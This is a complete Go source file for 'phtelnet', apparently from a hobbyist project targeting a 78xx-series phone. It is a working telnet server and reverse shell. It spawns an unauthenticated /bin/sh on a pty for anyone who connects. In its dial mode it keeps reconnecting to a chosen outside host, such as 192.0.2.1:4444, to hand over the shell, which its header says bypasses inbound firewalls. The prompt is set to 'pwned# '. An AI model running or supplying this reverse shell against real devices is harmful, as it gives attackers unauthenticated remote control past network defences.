// phtelnet: self-contained telnet server / reverse shell for the 78xx phone.
//
//	phtelnet -listen :23          # serve telnet, spawn /bin/sh on a pty
//	phtelnet -dial HOST:PORT      # dial out (bypasses inbound firewall)
package main

import (
	"flag"
	"fmt"
	"log"
	"net"
	"os"
	"os/exec"
	"syscall"
	"sync"
	"time"

	"doomphone/internal/ptyx"
)

const (
	iac, will, wont, do, dont = 255, 251, 252, 253, 254
	optEcho, optSGA           = 1, 3
)

var sh = flag.String("sh", "/bin/sh", "shell to spawn")

func serve(ln net.Listener) {
	for {
		c, err := ln.Accept()
		if err != nil {
			log.Printf("accept: %v", err)
			return
		}
		go session(c)
	}
}

func dialDial(addr string) {
	for {
		c, err := net.DialTimeout("tcp", addr, 5*time.Second)
		if err != nil {
			log.Printf("dial %s: %v (retry 3s)", addr, err)
			time.Sleep(3 * time.Second)
			continue
		}
		session(c)
		log.Printf("session ended, redial")
		time.Sleep(2 * time.Second)
	}
}

func session(c net.Conn) {
	defer c.Close()
	log.Printf("session from %s", c.RemoteAddr())

	ptmx, slavePath, err := ptyx.Open(80, 24)
	if err != nil {
		log.Printf("pty: %v", err)
		return
	}
	defer ptmx.Close()
	slave, err := ptyx.SlavePath(slavePath)
	if err != nil {
		log.Printf("slave: %v", err)
		return
	}
	cmd := exec.Command(*sh)
	cmd.Dir = "/"
	cmd.Env = append(os.Environ(), "TERM=vt100", "PS1=pwned# ", "HOME=/root")
	cmd.Stdin, cmd.Stdout, cmd.Stderr = slave, slave, slave
	cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true, Setctty: true}
	if err := cmd.Start(); err != nil {
		log.Printf("sh: %v", err)
		slave.Close()
		return
	}
	slave.Close()

	// declare: server echoes, no go-ahead needed
	c.Write([]byte{iac, will, optEcho, iac, will, optSGA, iac, do, optSGA})

	done := make(chan struct{})
	var once sync.Once
	finish := func() { once.Do(func() { close(done) }) }
	go func() { // pty -> client (escape 0xFF as 0xFF 0xFF)
		buf := make([]byte, 4096)
		for {
			n, err := ptmx.Read(buf)
			if n > 0 {
				out := make([]byte, 0, n+8)
				for _, b := range buf[:n] {
					if b == iac {
						out = append(out, iac, iac)
					} else {
						out = append(out, b)
					}
				}
				if _, werr := c.Write(out); werr != nil {
					break
				}
			}
			if err != nil {
				break
			}
		}
		finish()
	}()
	go func() { // client -> pty (strip negotiation)
		buf := make([]byte, 4096)
		for {
			n, err := c.Read(buf)
			if n > 0 {
				if perr := feedPtmx(ptmx, c, buf[:n]); perr != nil {
					break
				}
			}
			if err != nil {
				break
			}
		}
		finish()
	}()
	<-done
	cmd.Process.Kill()
	cmd.Wait()
}

// feedPtmx strips telnet negotiation from client input, agreeing to requests.
func feedPtmx(ptmx *os.File, c net.Conn, b []byte) error {
	for len(b) > 0 {
		i := indexFF(b)
		if i < 0 {
			_, err := ptmx.Write(b)
			return err
		}
		if _, err := ptmx.Write(b[:i]); err != nil {
			return err
		}
		b = b[i:]
		if len(b) < 2 {
			return nil
		}
		if b[1] == iac { // escaped 0xFF
			if _, err := ptmx.Write([]byte{iac}); err != nil {
				return err
			}
			b = b[2:]
			continue
		}
		if len(b) < 3 {
			return nil
		}
		cmd, opt := b[1], b[2]
		b = b[3:]
		switch cmd {
		case do:
			c.Write([]byte{iac, will, opt})
		case dont:
			c.Write([]byte{iac, wont, opt})
		}
	}
	return nil
}

func indexFF(b []byte) int {
	for i, c := range b {
		if c == iac {
			return i
		}
	}
	return -1
}

func main() {
	listen := flag.String("listen", "", "listen address, e.g. :23")
	dial := flag.String("dial", "", "dial-out address, e.g. 192.0.2.1:4444")
	flag.Parse()
	switch {
	case *listen != "":
		ln, err := net.Listen("tcp", *listen)
		if err != nil {
			log.Fatal(err)
		}
		fmt.Printf("phtelnet listening on %s\n", *listen)
		serve(ln)
	case *dial != "":
		fmt.Printf("phtelnet dialing %s\n", *dial)
		dialDial(*dial)
	default:
		log.Fatal("use -listen or -dial")
	}
}
